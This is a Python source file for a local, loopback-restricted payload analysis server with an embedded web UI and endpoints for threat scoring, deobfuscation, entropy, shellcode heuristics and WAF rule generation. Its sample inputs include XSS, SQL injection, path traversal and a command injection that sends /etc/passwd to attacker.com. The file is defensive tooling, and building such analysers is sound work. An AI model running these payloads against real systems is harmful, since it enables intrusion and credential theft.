"""
Payload Entropy & Threat Studio UI & REST API Server (design influenced by Material 3 tokens).
Zero third-party runtime dependencies.
"""

from __future__ import annotations

import json
import os
import re
import sys
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Dict, Optional

from payload_entropy_studio.deobfuscator import DeobfuscationEngine
from payload_entropy_studio.entropy_engine import analyze_entropy_profile
from payload_entropy_studio.threat_analyzer import ThreatAnalyzer
from payload_entropy_studio.waf_generator import generate_waf_rules

SERVER_START_TIME = time.time()

EMBEDDED_STUDIO_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Payload & Entropy Studio | Security Intelligence</title>
  <style>
    :root {
      --g-blue: #1a73e8;
      --g-blue-dark: #1557b0;
      --g-blue-light: #e8f0fe;
      --g-green: #1e8e3e;
      --g-green-light: #e6f4ea;
      --g-red: #d93025;
      --g-red-light: #fce8e6;
      --surface: #ffffff;
      --surface-variant: #f8f9fa;
      --border: #dadce0;
      --text: #202124;
      --text-secondary: #5f6368;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body { font-family: -apple-system, BlinkMacSystemFont, "Google Sans", "Segoe UI", Roboto, sans-serif; background: var(--surface-variant); color: var(--text); height: 100vh; display: flex; flex-direction: column; }
    header { background: var(--surface); border-bottom: 1px solid var(--border); padding: 0.75rem 1.5rem; display: flex; justify-content: space-between; align-items: center; }
    .brand { font-size: 1.15rem; font-weight: 600; color: var(--g-blue); display: flex; align-items: center; gap: 0.5rem; }
    .container { display: grid; grid-template-columns: 320px 1fr; flex: 1; overflow: hidden; }
    aside { background: var(--surface); border-right: 1px solid var(--border); padding: 1.25rem; overflow-y: auto; display: flex; flex-direction: column; gap: 1rem; }
    main { padding: 1.5rem; overflow-y: auto; display: flex; flex-direction: column; gap: 1.25rem; }
    .card { background: var(--surface); border: 1px solid var(--border); border-radius: 10px; padding: 1.25rem; }
    .btn { background: var(--g-blue); color: white; border: none; padding: 0.5rem 1rem; border-radius: 6px; font-weight: 600; cursor: pointer; }
    textarea { width: 100%; padding: 0.5rem 0.75rem; border: 1px solid var(--border); border-radius: 6px; font-family: monospace; font-size: 0.95rem; }
  </style>
</head>
<body>
  <header>
    <div class="brand"><span>🛡️</span> Payload & Entropy Studio</div>
  </header>
  <div class="container">
    <aside>
      <h3>Attack Examples</h3>
      <button class="btn" style="width:100%; margin-bottom:6px;" onclick="loadSample('xss')">XSS Vector</button>
      <button class="btn" style="width:100%; margin-bottom:6px;" onclick="loadSample('sqli')">SQLi Union</button>
      <button class="btn" style="width:100%; margin-bottom:6px;" onclick="loadSample('lfi')">LFI Traversal</button>
      <button class="btn" style="width:100%; margin-bottom:6px;" onclick="loadSample('cmd')">Cmd Injection</button>
    </aside>
    <main>
      <div class="card">
        <h3>Input Attack Payload</h3>
        <textarea id="payload-input" rows="3">%3Cscript%3Ealert(document.cookie)%3C/script%3E</textarea>
        <button class="btn" style="margin-top:0.75rem;" onclick="analyzePayload()">Analyze Security Threat</button>
      </div>
      <div class="card" id="analysis-box">
        <h3>Threat Evaluation</h3>
        <p id="threat-summary">Ready for security audit.</p>
      </div>
    </main>
  </div>
  <script>
    const samples = {
      xss: '%3Cscript%3Ealert(document.cookie)%3C/script%3E',
      sqli: "1' UNION SELECT 1,username,password FROM users--",
      lfi: '%252e%252e%252f%252e%252e%252fetc/passwd',
      cmd: '; cat /etc/passwd | curl -X POST https://attacker.com/data'
    };
    function loadSample(k) {
      document.getElementById('payload-input').value = samples[k];
      analyzePayload();
    }
    function escapeHtml(s) {
      return String(s == null ? '' : s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
    }
    async function analyzePayload() {
      const payload = document.getElementById('payload-input').value;
      const resp = await fetch('/api/analyze', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({payload})
      });
      const data = await resp.json();
      document.getElementById('threat-summary').innerHTML = `<strong>${escapeHtml(data.primary_threat)}</strong> (Severity: ${escapeHtml(data.severity)}, Risk: ${escapeHtml(data.risk_score)}/100)<br>Shannon Entropy: ${escapeHtml(data.entropy.shannon_entropy)} bits<br>Normalized: <code>${escapeHtml(data.normalized_payload)}</code>`;
    }
    analyzePayload();
  </script>
</body>
</html>"""


def _safe_rel(raw: str) -> str:
    """Request path -> safe relative path inside a static dir; '' (index) if it
    tries to climb out with '..' or is absolute. Raw request paths are not normalised."""
    from urllib.parse import unquote
    rel = unquote(str(raw or "")).replace("\\", "/").lstrip("/")
    parts = [p for p in rel.split("/") if p not in ("", ".")]
    if any(p == ".." for p in parts) or ":" in (parts[0] if parts else ""):
        return ""
    return "/".join(parts)


def _is_local_origin(origin) -> bool:
    """True for no Origin (CLI/curl/same-origin GET) or a localhost origin."""
    if not origin:
        return True
    from urllib.parse import urlparse
    try:
        u = urlparse(origin)
    except Exception:
        return False
    return u.scheme in ("http", "https") and (u.hostname or "") in ("localhost", "127.0.0.1", "::1")


def _cors_origin(handler) -> str:
    """Echo the Origin only when it is local; never '*'."""
    origin = handler.headers.get("Origin", "")
    return origin if origin and _is_local_origin(origin) else "http://127.0.0.1"


_TRUSTED_HOSTS = ("127.0.0.1", "localhost", "::1")
_MAX_BODY_BYTES = 1_048_576  # 1 MiB cap on JSON request bodies.


class _BadRequest(Exception):
    """Malformed request (bad Content-Length or JSON body) → HTTP 400."""


class _BodyTooLarge(Exception):
    """Oversized request body → HTTP 413."""


def _is_trusted_host(value) -> bool:
    """True only for loopback Host headers (DNS-rebinding guard)."""
    if not value:
        return False
    host = str(value).split("@")[-1].split(",")[0].strip()
    if host.startswith("["):
        hostname = host[1:].split("]")[0]
    else:
        hostname = host.split(":")[0].strip().lower()
    return hostname in _TRUSTED_HOSTS


def _parse_int(value, default, minimum, maximum, name="parameter"):
    """Safe bounded int parsing (raises _BadRequest on garbage)."""
    if value is None or value == "":
        return default
    try:
        number = int(value)
    except (ValueError, TypeError):
        raise _BadRequest(f"Invalid {name}: must be an integer")
    return min(max(number, minimum), maximum)


class PayloadHTTPHandler(BaseHTTPRequestHandler):
    """HTTP Request Handler for Studio Web UI and REST API."""

    server_version = "Payload-Entropy"
    sys_version = ""

    def _deny_non_loopback_host(self) -> bool:
        """Reject DNS-rebinding style Host headers with 403. True when denied."""
        if not _is_trusted_host(self.headers.get("Host", "")):
            self._send_json({"error": "Forbidden: non-loopback Host header"}, status=403)
            return True
        return False

    def _send_security_headers(self) -> None:
        """Loopback-hardened security headers on every response.

        No X-Frame-Options on purpose: it cannot express an allowlist and
        SAMEORIGIN would break the first-party Studio embed on :3000. The
        CSP frame-ancestors allowlist below is the enforced framing policy.
        """
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "strict-origin-when-cross-origin")
        # NOTE: script/style 'unsafe-inline' covers this page's own first-party
        # init scripts + presentational attributes + preset onclick handlers
        # (audited: no eval, no remote code, no user-input sinks — the server
        # echo path is escaped in the fallback page). Fonts allowlisted for the
        # JetBrains Mono / Space Grotesk webfonts.
        self.send_header(
            "Content-Security-Policy",
            "default-src 'self'; "
            "script-src 'self' 'unsafe-inline'; "
            "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; "
            "img-src 'self' data: blob:; "
            "font-src 'self' data: https://fonts.gstatic.com; "
            "connect-src 'self' http://127.0.0.1:* http://localhost:*; "
            "frame-ancestors 'self' http://127.0.0.1:3000 http://localhost:3000 http://127.0.0.1:* http://localhost:*; "
            "base-uri 'self'; "
            "object-src 'none'",
        )

    def end_headers(self) -> None:
        self._send_security_headers()
        super().end_headers()

    def _read_json_body(self) -> Dict[str, Any]:
        """Read and parse JSON request body (1 MiB cap; errors raise)."""
        raw_len = (self.headers.get("Content-Length", "0") or "0").split(",")[0].strip()
        try:
            content_len = int(raw_len) if raw_len else 0
        except ValueError:
            raise _BadRequest("Invalid Content-Length")
        if content_len < 0:
            raise _BadRequest("Invalid Content-Length")
        if content_len > _MAX_BODY_BYTES:
            raise _BodyTooLarge("Payload Too Large")
        if content_len == 0:
            return {}
        try:
            data = json.loads(self.rfile.read(content_len).decode("utf-8", errors="replace"))
        except json.JSONDecodeError as e:
            raise _BadRequest(f"Invalid JSON: {e}")
        return data if isinstance(data, dict) else {}

    def _set_cors_headers(self) -> None:
        self.send_header("Access-Control-Allow-Origin", _cors_origin(self))
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def _send_json(self, data: Any, status: int = 200) -> None:
        body = json.dumps(data).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self._set_cors_headers()
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self) -> None:
        if self._deny_non_loopback_host():
            return
        self.send_response(204)
        self._set_cors_headers()
        self.end_headers()

    def do_GET(self) -> None:
        if self._deny_non_loopback_host():
            return
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path

        if path in ("/health", "/api/health"):
            self._send_json({
                "status": "healthy",
                "service": "payload-entropy-studio",
                "version": "2.5.0",
                "sovereign": True,
                "uptime_seconds": round(time.time() - SERVER_START_TIME, 2),
                "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
            })
            return

        elif path == "/api/diagnostics":
            self._send_json({
                "platform": sys.platform,
                "python": sys.version,
                "zero_dependencies": True,
                "status": "HEALTHY"
            })
            return

        # Serve UI & Static Assets from public/
        public_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "public"))
        rel_path = _safe_rel(path)
        if not rel_path or rel_path in ("index.html", "studio"):
            rel_path = "index.html"
        target_file = os.path.abspath(os.path.join(public_dir, rel_path))

        if target_file.startswith(public_dir) and os.path.isfile(target_file):
            content_type = "text/html; charset=utf-8"
            if rel_path.endswith(".css"):
                content_type = "text/css; charset=utf-8"
            elif rel_path.endswith(".js"):
                content_type = "application/javascript; charset=utf-8"
            elif rel_path.endswith(".png"):
                content_type = "image/png"
            elif rel_path.endswith(".svg"):
                content_type = "image/svg+xml"
            elif rel_path.endswith(".json"):
                content_type = "application/json"

            with open(target_file, "rb") as f:
                content = f.read()
            self.send_response(200)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(content)))
            self._set_cors_headers()
            self.end_headers()
            self.wfile.write(content)
            return

        # Embedded UI fallback
        body = EMBEDDED_STUDIO_HTML.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self._set_cors_headers()
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self) -> None:

        if self._deny_non_loopback_host():
            return
        if not _is_local_origin(self.headers.get("Origin")):

            self.send_error(403, "Cross-origin request blocked")

            return
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path

        try:
            body = self._read_json_body()
        except _BodyTooLarge as e:
            self._send_json({"error": str(e)}, status=413)
            return
        except _BadRequest as e:
            self._send_json({"error": str(e)}, status=400)
            return

        payload = body.get("payload", "")
        analyzer = ThreatAnalyzer()
        deobfuscator = DeobfuscationEngine()

        if path == "/api/analyze":
            report = analyzer.analyze(payload)
            self._send_json(report.to_dict())
            return

        elif path == "/api/deobfuscate":
            res = deobfuscator.deobfuscate(payload)
            self._send_json(res.to_dict())
            return

        elif path == "/api/entropy":
            try:
                w_size = _parse_int(body.get("window_size", 32), 32, 1, 4096, "window_size")
            except _BadRequest as e:
                self._send_json({"error": str(e)}, status=400)
                return
            rep = analyze_entropy_profile(payload, window_size=w_size)
            self._send_json(rep.to_dict())
            return

        elif path == "/api/waf":
            report = analyzer.analyze(payload)
            rules = generate_waf_rules(report)
            self._send_json({
                "threat": report.primary_threat,
                "severity": report.severity.value,
                "rules": rules
            })
            return

        elif path == "/api/polyglot":
            from payload_entropy_studio.polyglot_analyzer import analyze_polyglot_payload
            rep = analyze_polyglot_payload(payload)
            self._send_json(rep.to_dict())
            return

        elif path == "/api/ast-obfuscation":
            from payload_entropy_studio.ast_obfuscation_detector import analyze_ast_obfuscation
            rep = analyze_ast_obfuscation(payload)
            self._send_json(rep.to_dict())
            return

        elif path == "/api/markov":
            from payload_entropy_studio.markov_lsh import (
                analyze_markov_lsh_profile,
                calculate_ngram_frequencies,
            )
            try:
                order = _parse_int(body.get("order", 2), 2, 1, 8, "order")
            except _BadRequest as e:
                self._send_json({"error": str(e)}, status=400)
                return
            rep = analyze_markov_lsh_profile(payload)
            out = rep.to_dict()
            out["ngrams"] = calculate_ngram_frequencies(payload, n=order)
            self._send_json(out)
            return

        elif path == "/api/lsh":
            from payload_entropy_studio.markov_lsh import (
                calculate_hamming_distance,
                calculate_simhash_similarity,
                compute_minhash,
                compute_simhash,
                estimate_jaccard_similarity,
                simhash_hex,
            )
            sh1 = compute_simhash(payload)
            mh1 = compute_minhash(payload, num_perm=32)
            hex_val = simhash_hex(sh1)
            res_d: Dict[str, Any] = {
                "simhash": hex_val,
                "simhash_hex": hex_val,
                "simhash_int": sh1,
                "minhash_signature": mh1,
            }
            compare_with = body.get("compare_with")
            if compare_with:
                sh2 = compute_simhash(compare_with)
                mh2 = compute_minhash(compare_with, num_perm=32)
                res_d["comparison"] = {
                    "other_simhash": simhash_hex(sh2),
                    "hamming_distance": calculate_hamming_distance(sh1, sh2),
                    "simhash_similarity": calculate_simhash_similarity(sh1, sh2),
                    "minhash_jaccard_similarity": estimate_jaccard_similarity(mh1, mh2),
                }
            self._send_json(res_d)
            return

        elif path == "/api/shellcode":
            from payload_entropy_studio.markov_lsh import detect_shellcode_heuristics
            is_hex = body.get("is_hex", False)
            p_data = payload
            if is_hex and isinstance(p_data, str):
                try:
                    p_data = bytes.fromhex(re.sub(r"\\[xX]|\s+", "", p_data))
                except Exception:
                    pass
            sc_rep = detect_shellcode_heuristics(p_data)
            self._send_json(sc_rep)
            return

        self._send_json({"error": f"Endpoint not found: {path}"}, status=404)

    def log_message(self, format: str, *args: Any) -> None:
        pass


def run_ui_server(host: str = "127.0.0.1", port: int = 8080) -> ThreadingHTTPServer:
    """Launch UI HTTP Server."""
    server = ThreadingHTTPServer((host, port), PayloadHTTPHandler)
    return server
